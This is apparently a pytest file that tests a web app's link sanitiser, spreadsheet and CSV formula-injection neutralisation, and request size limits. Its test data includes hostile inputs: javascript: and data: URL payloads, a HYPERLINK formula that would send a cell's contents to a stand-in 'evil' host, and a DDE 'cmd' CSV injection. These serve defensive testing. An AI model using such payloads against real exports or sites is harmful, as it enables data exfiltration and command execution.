"""Security hardening: safe links, spreadsheet exports, request size limits."""

from __future__ import annotations

import asyncio

from openpyxl import Workbook

from app.middleware.body_limit import BodySizeLimitMiddleware, limit_for
from app.schemas import _safe_link
from app.utils.spreadsheet_safety import neutralize_workbook, safe_csv_dict, safe_csv_value


def test_links_are_http_only():
    assert _safe_link("https://youtu.be/x") == "https://youtu.be/x"
    assert _safe_link("www.youtube.com/watch?v=1") == "https://www.youtube.com/watch?v=1"
    for bad in ("javascript:alert(1)", " JaVaScRiPt:alert(1)", "data:text/html,<b>x", "vbscript:x"):
        assert _safe_link(bad) is None
    assert _safe_link("/storage/a.pdf") == "/storage/a.pdf"
    assert _safe_link(None) is None


def test_typed_formulas_never_run_in_exports():
    workbook = Workbook()
    sheet = workbook.active
    sheet.append(["Riya", '=HYPERLINK("http://evil/?"&A1,"x")', 5])
    neutralize_workbook(workbook)
    cell = sheet["B1"]
    assert cell.data_type == "s" and cell.value.startswith("=HYPERLINK")
    assert sheet["C1"].value == 5

    assert safe_csv_value("=cmd|' /C calc'!A0") == "'=cmd|' /C calc'!A0"
    assert safe_csv_value("@SUM(1)") == "'@SUM(1)"
    assert safe_csv_value("-5") == "-5" and safe_csv_value("+91 98000") == "'+91 98000"
    assert safe_csv_dict({"a": "Sick leave", "b": 3}) == {"a": "Sick leave", "b": 3}


def _status(path: str, length: int, content_type: str) -> int:
    seen: dict = {}

    async def app(scope, receive, send):
        seen["status"] = 200

    async def send(message):
        if message["type"] == "http.response.start":
            seen["status"] = message["status"]

    scope = {"type": "http", "path": path, "headers": [(b"content-length", str(length).encode()), (b"content-type", content_type.encode())]}
    asyncio.run(BodySizeLimitMiddleware(app)(scope, None, send))
    return seen["status"]


def test_request_size_limits():
    mb = 1024 * 1024
    assert _status("/api/students", 21 * mb, "application/json") == 413
    assert _status("/api/students", 1 * mb, "application/json") == 200
    assert _status("/api/uploads/document", 120 * mb, "multipart/form-data; boundary=x") == 413
    assert _status("/api/uploads/document", 90 * mb, "multipart/form-data; boundary=x") == 200
    assert _status("/api/uploads/video", 900 * mb, "multipart/form-data; boundary=x") == 200
    assert limit_for("/api/uploads/video", "multipart/form-data") > limit_for("/api/x", "multipart/form-data")
